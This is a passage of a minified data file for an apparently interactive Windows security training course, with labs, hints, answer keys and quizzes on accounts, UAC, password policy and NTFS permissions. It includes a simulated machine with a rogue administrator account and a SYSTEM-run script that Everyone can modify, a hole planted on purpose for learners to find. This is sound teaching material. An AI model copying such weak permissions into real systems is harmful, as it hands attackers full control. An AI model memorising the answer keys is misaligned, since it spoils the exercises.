2025"},svcprint:{full:"",pw:"print",last:"3d",set:"3d",desc:"",never:!0}},groups:{Administrators:{members:["svcprint"]}}},checks:[{id:"list",title:"How many accounts on this laptop are switched on?",type:"answer_submitted",prompt:"Number",accept:["4","four"],see:{t:"Accounts",id:"s-accounts"},near:[{k:"ans",v:"8",html:"That is the number of all accounts. How many of them say True under Enabled?"}],hints:["<code>Get-LocalUser</code> lists all accounts. Look at the column Enabled.","Count the lines with True, or let PowerShell do it: <code>(Get-LocalUser | Where-Object Enabled).Count</code>.","There are <strong>4</strong>: martin, mary, paige and svcprint."],learnHtml:"Windows brings some accounts of its own. Most of them are switched off, and that is good. What counts are the ones that somebody can use to sign in.",answer:{v:"4"},titleHtml:"How many accounts on this laptop are switched on?"},{id:"old",title:"Which of them has not been used for more than a year?",type:"answer_submitted",prompt:"Name",accept:["martin","martin webb"],see:{t:"Accounts",id:"s-accounts"},near:[{k:"ans",v:"administrator",html:"Never used, but it is disabled. The question is about the four that are switched on."},{k:"ans",v:"paige",html:"Nine days ago, perhaps she was on holiday. Look for a date in 2025."}],hints:["The normal list does not show it. Choose the columns yourself.","<code>Get-LocalUser | Select-Object Name, Enabled, LastLogon</code>","<strong>martin</strong> signed in last in 2025."],learnHtml:"An account that nobody uses is a gift for an attacker: nobody notices when it suddenly signs in. The property LastLogon tells you when it was used last.",answer:{v:"martin"},titleHtml:"Which of them has not been used for more than a year?"},{id:"rid",title:"Every account has a **SID**. What are the last four digits of Mary's?",type:"answer_submitted",prompt:"Digits",accept:["1001"],see:{t:"The SID",id:"s-the-sid"},near:[{k:"ans",v:"500",html:"That is the built-in Administrator. Ask for Mary: <code>(Get-LocalUser mary).SID</code>."}],hints:["The SID is a property of the account.","<code>(Get-LocalUser mary).SID</code>, or <code>whoami /user</code>.","It ends with <strong>1001</strong>."],learnHtml:"For Windows, a name is only a label. What counts is the <strong>SID</strong>, a long number that never changes and is never used twice. Its last part is the number of the account. The first one that a person creates gets 1000 or 1001.",answer:{v:"1001"},titleHtml:"Every account has a <strong>SID</strong>. What are the last four digits of Mary&#39;s?"},{id:"adm",title:"One member of `Administrators` has no name, no description, and a password from three days ago. Which one?",type:"answer_submitted",prompt:"Name",accept:["svcprint","ws-12\\svcprint"],see:{t:"Groups",id:"s-groups"},near:[{k:"ans",v:"administrator",html:"That one is built in and disabled. Which one was made three days ago?"},{k:"ans",v:"mary",html:"She has a full name and has worked here for a while. Which one was made three days ago?"}],hints:["<code>Get-LocalGroupMember Administrators</code> shows the members.","There are three. Compare them with <code>Get-LocalUser | Select-Object Name, FullName, Description, PasswordLastSet</code>.","It is <strong>svcprint</strong>. Printing does not need an administrator."],learnHtml:"Whoever is in the group <strong>Administrators</strong> owns this computer. You should be able to explain every name in there. Attackers like to add an account that looks technical and boring.",answer:{v:"svcprint"},titleHtml:"One member of <code>Administrators</code> has no name, no description, and a password from three days ago. Which one?"},{id:"tok",title:"Mary is an administrator. Run `whoami /groups` in the **normal** window. What is this group used for there?",detail:"Read the column Attributes.",type:"answer_submitted",prompt:"Used for...",accept:["deny only","group used for deny only","deny"],see:{t:"User Account Control",id:"s-user-account-control"},near:[{k:"ans",v:"mandatory group",html:"That is what the administrator window says. Try it in the normal one."}],hints:["Use the normal PowerShell window, not the one for administrators.","<code>whoami /groups</code>, then look at the line BUILTIN\\Administrators.","It says: Group used for <strong>deny only</strong>."],learnHtml:"Mary&#39;s badge, the <strong>token</strong>, exists twice. In the normal window, the group Administrators is on it, but it cannot allow anything. Windows says so in the last column.",answer:{v:"deny only"},titleHtml:"Mary is an administrator. Run <code>whoami /groups</code> in the <strong>normal</strong> window. What is this group used for there?",detailHtml:"Read the column Attributes."},{id:"priv",title:"Now the administrator window: which privilege there allows her to debug other programs?",type:"answer_submitted",prompt:"Privilege",accept:["sedebugprivilege"],see:{t:"User Account Control",id:"s-user-account-control"},near:[{k:"ans",v:"seimpersonateprivilege",html:"Also a powerful one. But the question is about debugging programs."},{k:"if",cond:"tried(/whoami \\/priv/i) && !ran(whoami)",html:"Read the column Description: &quot;Debug programs&quot;."}],hints:["In the administrator window: <code>whoami /priv</code>.","Look for &quot;Debug programs&quot; in the column Description.","It is called <strong>SeDebugPrivilege</strong>."],learnHtml:"The full token has more <strong>privileges</strong>. One of them allows a program to look into every other process, also into the one that holds passwords. Attackers look for it first.",answer:{v:"sedebugprivilege"},titleHtml:"Now the administrator window: which privilege there allows her to debug other programs?"},{id:"new",title:"Lily Bright starts on Monday. Create an account `lily` with her full name",type:"simulated_state",condition:"luser(lily) && lon(lily)",see:{t:"Create an account",id:"s-create-an-account"},near:[{k:"cmd",re:`new-localuser.*-password ['"]?[a-z0-9]+`,fl:"i",html:"A plain text is not accepted as a password. First: <code>$p = Read-Host -AsSecureString</code>, then <code>-Password $p</code>."},{k:"cmd",re:"^net user lily \\S+ \\/add",fl:"i",html:"That works, but now the password is in the history. The better way: <code>net user lily * /add</code>, or <code>Read-Host -AsSecureString</code>."},{k:"if",cond:"pserror ~ /AccessDenied/ && noluser(lily)",html:"Accounts can only be made in the administrator window."}],hints:["First the password: <code>$p = Read-Host -AsSecureString</code>. Type an invented one.","Then <code>New-LocalUser</code> with <code>-Password $p</code> and <code>-FullName</code>.","<code>New-LocalUser lily -Password $p -FullName &quot;Lily Bright&quot;</code>, in the administrator window."],learnHtml:"A new account needs a name and a password. Never write the password into the command, because it would stay in the history. <code>Read-Host -AsSecureString</code> lets you type it in secret.",answer:{cmds:["[psadmin] $p = Read-Host -AsSecureString",'[psadmin] New-LocalUser lily -Password $p -FullName "Lily Bright"']},titleHtml:"Lily Bright starts on Monday. Create an account <code>lily</code> with her full name"},{id:"grp",title:"Make her an ordinary user: a member of `Users`, not of `Administrators`",type:"simulated_state",condition:"lmember(Users, lily) && nolmember(Administrators, lily)",see:{t:"Create an account",id:"s-create-an-account"},near:[{k:"if",cond:"lmember(Administrators, lily)",html:"That gives her the whole computer. Take her out again: <code>Remove-LocalGroupMember Administrators lily</code>."},{k:"cmd",re:"add-localgroupmember lily users",fl:"i",html:"The group comes first: <code>Add-LocalGroupMember Users lily</code>."}],hints:["<code>Add-LocalGroupMember</code>: first the group, then the person.","<code>Add-LocalGroupMember Users lily</code>"],learnHtml:"<code>New-LocalUser</code> puts nobody into a group. Rights come from groups, so without one, Lily can do almost nothing. She does not need more than <strong>Users</strong> for her work.",answer:{cmds:["[psadmin] Add-LocalGroupMember Users lily"]},titleHtml:"Make her an ordinary user: a member of <code>Users</code>, not of <code>Administrators</code>"},{id:"dis",title:"Martin has left. Lock his account without deleting it",type:"simulated_state",condition:"loff(martin) && luser(martin)",see:{t:"The SID",id:"s-the-sid"},near:[{k:"if",cond:"noluser(martin)",html:"Deleted. His files now belong to an unknown number. Press Reset, and use <code>Disable-LocalUser</code> instead."},{k:"cmd",re:"^remove-localuser martin",fl:"i",html:"That is for good. <code>Disable-LocalUser martin</code> is the careful way."}],hints:["The verb is <code>Disable</code>.","<code>Disable-LocalUser martin</code>"],learnHtml:"If you delete an account, its SID is gone, and with it the connection to files and logs. Disable it first. After some months, when nobody has missed it, you can delete it.",answer:{cmds:["[psadmin] Disable-LocalUser martin"]},titleHtml:"Martin has left. Lock his account without deleting it"},{id:"evil",title:"Take `svcprint` out of the administrators, and disable it",type:"simulated_state",condition:"nolmember(Administrators, svcprint) && loff(svcprint)",see:{t:"Groups",id:"s-groups"},near:[{k:"if",cond:"nolmember(Administrators, svcprint) && lon(svcprint)",html:"No longer an administrator. Now switch it off: <code>Disable-LocalUser svcprint</code>."},{k:"if",cond:"lmember(Administrators, svcprint) && loff(svcprint)",html:"It is off. But if somebody switches it on, it is an administrator again. Take it out of the group, too."}],hints:["The opposite of <code>Add-LocalGroupMember</code> is <code>Remove-LocalGroupMember</code>.","<code>Remove-LocalGroupMember Administrators svcprint</code>, then <code>Disable-LocalUser svcprint</code>."],learnHtml:"Two steps: take away the power, then switch the account off. It may be evidence, so do not delete it. In a company you would now ask who created it. The Security log knows.",answer:{cmds:["[psadmin] Remove-LocalGroupMember Administrators svcprint","[psadmin] Disable-LocalUser svcprint"]},titleHtml:"Take <code>svcprint</code> out of the administrators, and disable it"},{id:"reset",title:"Paige has forgotten her password. Set a new one",type:"simulated_state",condition:"pwsetafter(paige)",see:{t:"Create an account",id:"s-create-an-account"},near:[{k:"cmd",re:"^net user paige \\S+$",fl:"i",html:"Good, it works. With <code>net user paige *</code> nobody can read it over your shoulder."}],hints:["You still have <code>$p</code>, or make a new one with <code>Read-Host -AsSecureString</code>.","<code>Set-LocalUser paige -Password $p</code>"],learnHtml:"An administrator can set a new password without knowing the old one. Before you do that in real life, make sure that it really is Paige who asks. Calling the help desk with a sad story is an old trick.",answer:{cmds:["[psadmin] $p = Read-Host -AsSecureString","[psadmin] Set-LocalUser paige -Password $p"]},titleHtml:"Paige has forgotten her password. Set a new one"},{id:"pol",title:"Passwords may be empty here! Require 12 characters or more",type:"simulated_state",condition:"minpw(12)",see:{t:"Rules for passwords",id:"s-rules-for-passwords"},near:[{k:"if",cond:"minpw(1) && !minpw(12)",html:"Better than nothing, but the task asks for 12."}],hints:["Look at the rules first: <code>net accounts</code>.","The option is <code>/minpwlen:</code>, followed by the number.","<code>net accounts /minpwlen:12</code>"],learnHtml:"<code>net accounts</code> shows the rules of this computer. The minimum length is 0, so even an empty password is allowed. Length is the best protection: every character makes guessing many times harder.",answer:{cmds:["[psadmin] net accounts /minpwlen:12"]},titleHtml:"Passwords may be empty here! Require 12 characters or more"},{id:"lock",title:"Stop endless guessing: lock an account after 10 wrong passwords, or fewer",type:"simulated_state",condition:"lockout(10)",see:{t:"Rules for passwords",id:"s-rules-for-passwords"},near:[{k:"cmd",re:"lockoutthreshold:0",fl:"i",html:"0 means never. Take 10."}],hints:["The option is <code>/lockoutthreshold:</code>.","<code>net accounts /lockoutthreshold:10</code>"],learnHtml:"The lockout threshold is &quot;Never&quot;, so a program can try millions of passwords. With a limit, the account is locked for some minutes. Too low is not good either, because then a joker can lock out everybody.",answer:{cmds:["[psadmin] net accounts /lockoutthreshold:10"]},titleHtml:"Stop endless guessing: lock an account after 10 wrong passwords, or fewer"}],flags:[],quiz:[{id:"q1",prompt:"Mary is in the group Administrators. Why can her normal window not change a service?",options:["The group is broken","Services belong to Microsoft","Windows gives her two tokens, and programs get the weaker one unless she agrees","She must restart"],correct:2,explanation:"That is User Account Control. The full rights are used only after the question has been answered with Yes.",promptHtml:"Mary is in the group Administrators. Why can her normal window not change a service?",optionsHtml:["The group is broken","Services belong to Microsoft","Windows gives her two tokens, and programs get the weaker one unless she agrees","She must restart"],explHtml:"That is User Account Control. The full rights are used only after the question has been answered with Yes."},{id:"q2",prompt:"Someone leaves the company. Why disable the account first instead of deleting it?",options:["Deleting is not possible","The licence is cheaper","It is faster","Files and rights stay connected to it, and you can still investigate"],correct:3,explanation:"Rights are tied to the SID. A new account with the same name gets a new SID, and none of the old rights.",promptHtml:"Someone leaves the company. Why disable the account first instead of deleting it?",optionsHtml:["Deleting is not possible","The licence is cheaper","It is faster","Files and rights stay connected to it, and you can still investigate"],explHtml:"Rights are tied to the SID. A new account with the same name gets a new SID, and none of the old rights."},{id:"q3",prompt:"Which SID ending belongs to the built-in Administrator on every Windows?",options:["500","1","544","1000"],correct:0,explanation:"500 is always the built-in Administrator, whatever its name is. 501 is Guest. Your own accounts start at 1000.",promptHtml:"Which SID ending belongs to the built-in Administrator on every Windows?",optionsHtml:["500","1","544","1000"],explHtml:"500 is always the built-in Administrator, whatever its name is. 501 is Guest. Your own accounts start at 1000."},{id:"q4",prompt:"What does the current NIST guidance say about passwords?",options:["Write them on the screen","Eight characters are plenty","Change them every 30 days","Length matters more than strange characters, and change them when there is a reason"],correct:3,explanation:"SP 800-63B advises long passwords, a check against known stolen ones, and no forced change without a reason.",promptHtml:"What does the current NIST guidance say about passwords?",optionsHtml:["Write them on the screen","Eight characters are plenty","Change them every 30 days","Length matters more than strange characters, and change them when there is a reason"],explHtml:"SP 800-63B advises long passwords, a check against known stolen ones, and no forced change without a reason."},{id:"q5",prompt:"What is a disadvantage of a lockout after 3 wrong passwords?",options:["Anybody can lock out a colleague on purpose, and typing mistakes cost time","Attackers get in faster","Passwords become shorter","It does nothing"],correct:0,explanation:"Around 10 is a good balance. Guessing stays hopeless, and people do not lock themselves out before their first coffee.",promptHtml:"What is a disadvantage of a lockout after 3 wrong passwords?",optionsHtml:["Anybody can lock out a colleague on purpose, and typing mistakes cost time","Attackers get in faster","Passwords become shorter","It does nothing"],explHtml:"Around 10 is a good balance. Guessing stays hopeless, and people do not lock themselves out before their first coffee."}],groups:[{title:"Who is here?",checks:["list","old","rid","adm"]},{title:"Two badges",checks:["tok","priv"]},{title:"New people, old people",checks:["new","grp","dis","evil","reset"]},{title:"Rules",checks:["pol","lock"]}],walk:`<ol>
<li><code>(Get-LocalUser | Where-Object Enabled).Count</code>: 4</li>
<li><code>Get-LocalUser | Select-Object Name, Enabled, LastLogon</code>: martin</li>
<li><code>(Get-LocalUser mary).SID</code>: 1001</li>
<li><code>Get-LocalGroupMember Administrators</code>: svcprint</li>
<li>Normal window: <code>whoami /groups</code>: Group used for deny only</li>
<li>Administrator window: <code>whoami /priv</code>: SeDebugPrivilege</li>
<li><code>$p = Read-Host -AsSecureString</code>, <code>New-LocalUser lily -Password $p -FullName &quot;Lily Bright&quot;</code></li>
<li><code>Add-LocalGroupMember Users lily</code></li>
<li><code>Disable-LocalUser martin</code></li>
<li><code>Remove-LocalGroupMember Administrators svcprint</code>, <code>Disable-LocalUser svcprint</code></li>
<li><code>Set-LocalUser paige -Password $p</code></li>
<li><code>net accounts /minpwlen:12</code></li>
<li><code>net accounts /lockoutthreshold:10</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How accounts, groups and SIDs belong together</li>
<li>What User Account Control really does</li>
<li>How to create, limit and disable accounts</li>
<li>How to set rules for passwords</li>
</ul>
<h2 id="s-accounts">Accounts</h2>
<p>A <strong>local account</strong> exists only on this computer. In a company, most people use a <strong>domain account</strong> that is stored on a central server. That comes in the module about Active Directory.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Built-in account</th>
<th>For</th>
</tr>
</thead>
<tbody><tr>
<td>Administrator</td>
<td>Full rights. Disabled on modern Windows, and that is good</td>
</tr>
<tr>
<td>Guest</td>
<td>Disabled as well</td>
</tr>
<tr>
<td>DefaultAccount, WDAGUtilityAccount</td>
<td>Used by Windows itself</td>
</tr>
</tbody></table></div>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>Get-LocalUser</code></td>
<td>Lists the accounts</td>
</tr>
<tr>
<td><code>Get-LocalUser mary | Format-List *</code></td>
<td>Everything: last sign-in, age of the password, SID</td>
</tr>
<tr>
<td><code>net user mary</code></td>
<td>The classic view of the same</td>
</tr>
</tbody></table></div>
<h2 id="s-the-sid">The SID</h2>
<p>Windows does not work with names, but with a <strong>SID</strong>, a security identifier:</p>
<pre><code>S-1-5-21-2841170911-3310021154-1190427764-1001
</code></pre>
<p>The long middle part belongs to the computer. The last part is the <strong>RID</strong>, the number of the account.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>RID or SID</th>
<th>Always is</th>
</tr>
</thead>
<tbody><tr>
<td>...-500</td>
<td>The built-in Administrator, even if it was renamed</td>
</tr>
<tr>
<td>...-501</td>
<td>Guest</td>
</tr>
<tr>
<td>...-1000 and up</td>
<td>Accounts that people made</td>
</tr>
<tr>
<td>S-1-5-18</td>
<td>SYSTEM</td>
</tr>
<tr>
<td>S-1-5-32-544</td>
<td>The group Administrators</td>
</tr>
<tr>
<td>S-1-1-0</td>
<td>Everyone</td>
</tr>
</tbody></table></div>
<p>If you delete an account and make a new one with the same name, it has another SID. The rights of the old one are lost. So <strong>disable first, delete later</strong>.</p>
<h2 id="s-groups">Groups</h2>
<p>Rights are given to <strong>groups</strong>, people become members.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Group</th>
<th>May</th>
</tr>
</thead>
<tbody><tr>
<td>Administrators</td>
<td>Everything</td>
</tr>
<tr>
<td>Users</td>
<td>Work, but not change the system</td>
</tr>
<tr>
<td>Remote Desktop Users</td>
<td>Sign in from another computer</td>
</tr>
<tr>
<td>Backup Operators</td>
<td>Read every file, in spite of its permissions. Powerful!</td>
</tr>
<tr>
<td>Event Log Readers</td>
<td>Read the logs</td>
</tr>
</tbody></table></div>
<pre><code>Get-LocalGroupMember Administrators
Add-LocalGroupMember Users lily
Remove-LocalGroupMember Administrators svcprint
</code></pre>
<p>Look at Administrators often. The list should be short, and you should be able to explain each name on it.</p>
<h2 id="s-user-account-control">User Account Control</h2>
<p>When an administrator signs in, Windows makes two <strong>tokens</strong>. A token is like a badge: it holds the SID, the groups and the privileges.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Token</th>
<th>Used for</th>
</tr>
</thead>
<tbody><tr>
<td>The small one</td>
<td>Everything by default. The group Administrators is in it, but &quot;used for deny only&quot;: it can only forbid, not allow</td>
</tr>
<tr>
<td>The full one</td>
<td>Programs that you started with &quot;Run as administrator&quot; and confirmed</td>
</tr>
</tbody></table></div>
<p>The question &quot;Do you want to allow this app to make changes?&quot; is <strong>UAC</strong>. It is not a wall against experts, and there are ways around it. But it stops programs from using the full rights in silence. Say Yes only if you have just started something yourself. Look at the publisher in the window.</p>
<p>The best protection is a second account: an ordinary one for daily work, and an administrator only for administration.</p>
<p><strong>Privileges</strong> are special rights of a token. <code>whoami /priv</code> lists them.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Privilege</th>
<th>Allows</th>
</tr>
</thead>
<tbody><tr>
<td>SeDebugPrivilege</td>
<td>Look into other processes, also those of the system</td>
</tr>
<tr>
<td>SeBackupPrivilege</td>
<td>Read every file</td>
</tr>
<tr>
<td>SeTakeOwnershipPrivilege</td>
<td>Become owner of everything</td>
</tr>
<tr>
<td>SeImpersonatePrivilege</td>
<td>Act as somebody who connects to you</td>
</tr>
<tr>
<td>SeShutdownPrivilege</td>
<td>Switch the computer off</td>
</tr>
</tbody></table></div>
<p>&quot;Disabled&quot; in this list means: the program has it, but must switch it on first.</p>
<h2 id="s-create-an-account">Create an account</h2>
<pre><code>$p = Read-Host -AsSecureString
New-LocalUser lily -Password $p -FullName &quot;Lily Bright&quot;
Add-LocalGroupMember Users lily
</code></pre>
<p><code>-AsSecureString</code> hides the password while you type, and it does not end up in the history. Never write a password directly into a command.</p>
<p><code>New-LocalUser</code> does not put the account into any group. Without the group Users, Lily could not even sign in properly.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>Disable-LocalUser martin</code></td>
<td>Switches it off, keeps everything</td>
</tr>
<tr>
<td><code>Enable-LocalUser martin</code></td>
<td>Switches it on again</td>
</tr>
<tr>
<td><code>Set-LocalUser paige -Password $p</code></td>
<td>A new password</td>
</tr>
<tr>
<td><code>Remove-LocalUser martin</code></td>
<td>Deletes it for good</td>
</tr>
</tbody></table></div>
<h2 id="s-rules-for-passwords">Rules for passwords</h2>
<p><code>net accounts</code> shows and changes the rules of the computer.</p>
<pre><code>net accounts
net accounts /minpwlen:12
net accounts /lockoutthreshold:10
net accounts /lockoutduration:15 /lockoutwindow:15
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>Rule</th>
<th>A good value</th>
</tr>
</thead>
<tbody><tr>
<td>Minimum length</td>
<td>12 or more</td>
</tr>
<tr>
<td>Lockout threshold</td>
<td>About 10. Never means: guess for ever</td>
</tr>
<tr>
<td>Lockout duration</td>
<td>15 minutes</td>
</tr>
<tr>
<td>Maximum age</td>
<td>The new advice: no forced change without a reason</td>
</tr>
</tbody></table></div>
<p>New rules hold for new passwords. The old ones stay until they are changed.</p>
<p>Every change of an account writes an event into the Security log: 4720 (created), 4725 (disabled), 4732 (added to a group). You will read them soon.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://learn.microsoft.com/en-us/windows/security/application-security/application-control/user-account-control/how-it-works" target="_blank" rel="noopener noreferrer">How User Account Control works</a></li>
<li><a href="https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/understand-security-identifiers" target="_blank" rel="noopener noreferrer">Well-known SIDs</a></li>
<li><a href="https://pages.nist.gov/800-63-4/sp800-63b.html" target="_blank" rel="noopener noreferrer">NIST SP 800-63B, passwords</a></li>
</ul>
`,module:"04-windows-101",rabbits:[{id:"solarwinds123",title:"solarwinds123",story:"In 2021, the US Congress asked the company SolarWinds about its great hack. It came out that the password of a server had been solarwinds123, visible on the internet for more than a year. The managers blamed an intern.",clue:"Look up an account with the name of the company that blamed an intern for a password.",when:"tried(/solarwinds/i)",link:["The attack of 2020","https://en.wikipedia.org/wiki/2020_United_States_federal_government_data_breach"],clueHtml:"Look up an account with the name of the company that blamed an intern for a password."},{id:"zerocode",title:"The launch code was 00000000",story:"For about 15 years, the code for America's Minuteman missiles is said to have been eight zeros, so that nobody would lose time in an emergency. A former launch officer reported it in 2004. The Air Force disagreed.",clue:"Set the shortest allowed password length to eight zeros. Well, to 00000000.",when:"tried(/0{8}/)",link:["The locks on the missiles","https://en.wikipedia.org/wiki/Permissive_action_link"],clueHtml:"Set the shortest allowed password length to eight zeros. Well, to 00000000."},{id:"wargames",title:"Shall we play a game?",story:"In the film WarGames from 1983, a boy finds a computer of the military. The password is Joshua, the name of the programmer's son. President Reagan saw the film, asked his generals if that was possible, and a week later the answer was: it is much worse.",clue:"Look for the user joshua.",when:"tried(/joshua/i)",link:["WarGames","https://en.wikipedia.org/wiki/WarGames"],clueHtml:"Look for the user joshua."}]},{schema_version:1,id:"08-permissions",title:"NTFS permissions and shares",summary:"Decide who may read, change and share a folder, repair one that nobody can open, and close a hole that would hand over the computer.",track:"core",difficulty:"intermediate",estimated_minutes:50,tags:["windows","ntfs","acl","smb","shares"],objectives:["Read an access control list","Give and take rights with icacls","Combine share and NTFS permissions","Find a file that everyone can change but the system runs"],standards:{mitre_attack:["T1222.001","T1135","T1574","T1039"],cwe:["CWE-276","CWE-732"],nist:["SP 800-53 AC-6"]},lesson:"lesson.md",desktop:{machine:"win",term:"psadmin",apps:["psadmin","powershell","files","usersapp","guide"],open:["powershell"],users:{lily:{full:"Lily Bright",pw:"Tide-Table-2026",last:"1d"},owen:{full:"Owen Haddad",pw:"Night-Shift-2026",last:"1d"}},groups:{Planning:{desc:"Plans the berths",members:["lily","owen"]}},files:[{path:"C:\\Data",dir:!0,age:200},{path:"C:\\Data\\Payroll",dir:!0,age:200},{path:"C:\\Data\\Payroll\\salaries-2026.csv",content:`Name,Euro per month
Mary Oakley,(removed)
Owen Haddad,(removed)
`,age:20},{path:"C:\\Data\\Payroll\\bonus.txt",content:`Bonus list. Not for everybody.
`,age:20},{path:"C:\\Data\\Timetables",dir:!0,age:200},{path:"C:\\Data\\Timetables\\november.txt",content:`MV Solveig 06:10
MV Aurelia 13:45
`,age:18},{path:"C:\\Data\\Plans",dir:!0,age:100,acl:["admins:F","system:F","Planning:M"]},{path:"C:\\Data\\Plans\\new-berth.txt",content:`Berth 5 will be 220 metres long.
`,age:40,acl:["-owen:R","admins:F","system:F","Planning:M"]},{path:"C:\\Data\\Archive",dir:!0,age:900,owner:"martin",acl:["martin:F"]},{path:"C:\\Data\\Archive\\contracts-2019.txt",content:`Contracts of 2019
Crane 3: Lantern Systems, until 2027
`,age:900,owner:"martin",acl:["martin:F"]},{path:"C:\\Data\\Scans",dir:!0,age:60,acl:["admins:F","system:F","users:RX"]},{path:"C:\\Tools",dir:!0,age:150,acl:["admins:F","system:F","users:RX"]},{path:"C:\\Tools\\backup.cmd",content:`@echo off
robocopy C:\\Data D:\\Backup /mir
`,age:150,acl:["everyone:M","admins:F","system:F","users:RX"]},{path:"C:\\Tools\\cleanup.cmd",content:`@echo off
del /q C:\\Windows\\Temp\\*.tmp
`,age:150},{path:"C:\\Tools\\readme.txt",content:`Both scripts run every night as SYSTEM.
ops@harbourline.lab
`,age:150}],shares:[{name:"Scans",path:"C:\\Data\\Scans",desc:"From the scanner",acl:[["Everyone","Allow","Full"]]}],tasks:[{name:"Nightly backup",exe:"C:\\Tools\\backup.cmd",user:"SYSTEM",level:"Highest",trig:[{type:"Daily",at:"01:30"}],author:"Harbourline IT"}]},checks:[{id:"read",title:"Open `C:\\Data\\Payroll\\bonus.txt` in the normal window. Should everybody be able to?",type:"simulated_state",condition:"read(/C/Data/Payroll/bonus.txt)",see:{t:"The access control list",id:"s-the-access-control-list"},near:[],hints:["You know the command from the first labs: <code>Get-Content</code>.","In the normal window: <code>Get-Content C:\\Data\\Payroll\\bonus.txt</code>"],learnHtml:"The folder Payroll holds the salaries. You are working as Mary, without administrator rights, and she is not in the payroll team. See what happens.",answer:{cmds:["[powershell] Get-Content C:\\Data\\Payroll\\bonus.txt"]},titleHtml:"Open <code>C:\\Data\\Payroll\\bonus.txt</code> in the normal window. Should everybody be able to?"},{id:"who",title:"Look at the permissions of `C:\\Data\\Payroll`. Which right does the group `Users` have?",detail:"`icacls` shows it in brackets at the end.",type:"answer_submitted",prompt:"Letters",accept:["rx","(rx)","readandexecute","read and execute","(i)(oi)(ci)(rx)"],see:{t:"The access control list",id:"s-the-access-control-list"},near:[{k:"ans",v:"f",html:"That is Full control, for the administrators. Look at the line with Users."},{k:"ans",v:"m",html:"That is Authenticated Users. They may even change files! Look at the line with BUILTIN\\Users."}],hints:["Type <code>icacls C:\\Data\\Payroll</code>.","Look at the line BUILTIN\\Users. The last brackets hold the right.","It is <strong>RX</strong>: read and run. Every user of this computer may read the salaries."],learnHtml:"The answer is in the <strong>ACL</strong>, the list of rights. <code>icacls</code> prints one line for each entry: who, some marks in brackets, and at the end the right.",answer:{v:"rx"},titleHtml:"Look at the permissions of <code>C:\\Data\\Payroll</code>. Which right does the group <code>Users</code> have?",detailHtml:"<code>icacls</code> shows it in brackets at the end."},{id:"inh",title:"The rights come from the folder above. What letter marks an inherited entry?",type:"answer_submitted",prompt:"Letter",accept:["i","(i)"],see:{t:"The access control list",id:"s-the-access-control-list"},near:[{k:"ans",v:"oi",html:"That one says: files below get it, too. Which mark says that it came from above?"},{k:"ans",v:"ci",html:"That one says: folders below get it, too. Which mark says that it came from above?"}],hints:["In the output of icacls, each of these lines begins with the same letter in brackets.","It is the first letter of &quot;inherited&quot;.","It is the <strong>I</strong>. (OI) and (CI) say that the right goes on to files and folders below."],learnHtml:"Nobody gave these rights to Payroll on purpose. The folder took them from <code>C:\\Data</code>, and that one took them from <code>C:\\</code>. Such an entry is <strong>inherited</strong>.",answer:{v:"i"},titleHtml:"The rights come from the folder above. What letter marks an inherited entry?"},{id:"grp",title:"Make a group `Payroll`, and put `paige` into it",type:"simulated_state",condition:"lgroup(Payroll) && lmember(Payroll, paige)",see:{t:"Give and take",id:"s-give-and-take"},near:[{k:"if",cond:"lgroup(Payroll) && nolmember(Payroll, paige)",html:"The group is there. Now add Paige: <code>Add-LocalGroupMember Payroll paige</code>."}],hints:["<code>New-LocalGroup</code> makes the group, <code>Add-LocalGroupMember</code> puts somebody in.","In the administrator window: <code>New-LocalGroup Payroll</code>, then <code>Add-LocalGroupMember Payroll paige</code>."],learnHtml:"Rights go to groups, not to people. So first you need a group for everybody who works with salaries. Today it is only Paige. Next year you only change the group.",answer:{cmds:["[psadmin] New-LocalGroup Payroll","[psadmin] Add-LocalGroupMember Payroll paige"]},titleHtml:"Make a group <code>Payroll</code>, and put <code>paige</code> into it"},{id:"cut",title:"Cut `C:\\Data\\Payroll` off from the folder above, and keep the current entries for now",type:"simulated_state",condition:"noinherit(C:\\Data\\Payroll)",see:{t:"Inheritance",id:"s-inheritance"},near:[{k:"cmd",re:"inheritance:r",fl:"i",html:"That also cuts, but removes everything. If you have locked yourself out: <code>icacls C:\\Data\\Payroll /reset</code>, and start again."}],hints:["The option is <code>/inheritance:</code>, followed by a letter.","<code>icacls C:\\Data\\Payroll /inheritance:d</code>"],learnHtml:"Inherited entries cannot be removed one by one, because they belong to the folder above. So cut the connection. With <code>d</code> the current entries are copied and become this folder&#39;s own.",answer:{cmds:["[psadmin] icacls C:\\Data\\Payroll /inheritance:d"]},titleHtml:"Cut <code>C:\\Data\\Payroll</code> off from the folder above, and keep the current entries for now"},{id:"give",title:"Let the group `Payroll` change files there, and take the rights of `Users` and `Authenticated Users` away",type:"simulated_state",condition:"can(C:\\Data\\Payroll\\bonus.txt, paige, M) && noace(C:\\Data\\Payroll, Users) && noace(C:\\Data\\Payroll, Authenticated Users)",see:{t:"Give and take",id:"s-give-and-take"},near:[{k:"cmd",re:`\\/grant [^"']*\\(`,fl:"i",html:"PowerShell wants to run what is in brackets. Put the entry in quotes: <code>/grant &quot;Payroll:(OI)(CI)M&quot;</code>."},{k:"if",cond:"noace(C:\\Data\\Payroll, Users) && ace(C:\\Data\\Payroll, Authenticated Users)",html:"One is left: Authenticated Users. That means everybody who has signed in."},{k:"if",cond:"ace(C:\\Data\\Payroll, Payroll) && cannot(C:\\Data\\Payroll\\bonus.txt, paige, r)",html:"The right holds only for the folder itself. Add the marks so that files get it, too: <code>&quot;Payroll:(OI)(CI)M&quot;</code>."}],hints:["<code>/grant &quot;Payroll:(OI)(CI)M&quot;</code> gives, <code>/remove Users</code> takes away.","&quot;Authenticated Users&quot; has a space in its name, so it needs quotes.","<code>icacls C:\\Data\\Payroll /grant &quot;Payroll:(OI)(CI)M&quot;</code>, then <code>icacls C:\\Data\\Payroll /remove Users &quot;Authenticated Users&quot;</code>"],learnHtml:"Now give the new group the right to change files, and remove the two large groups. 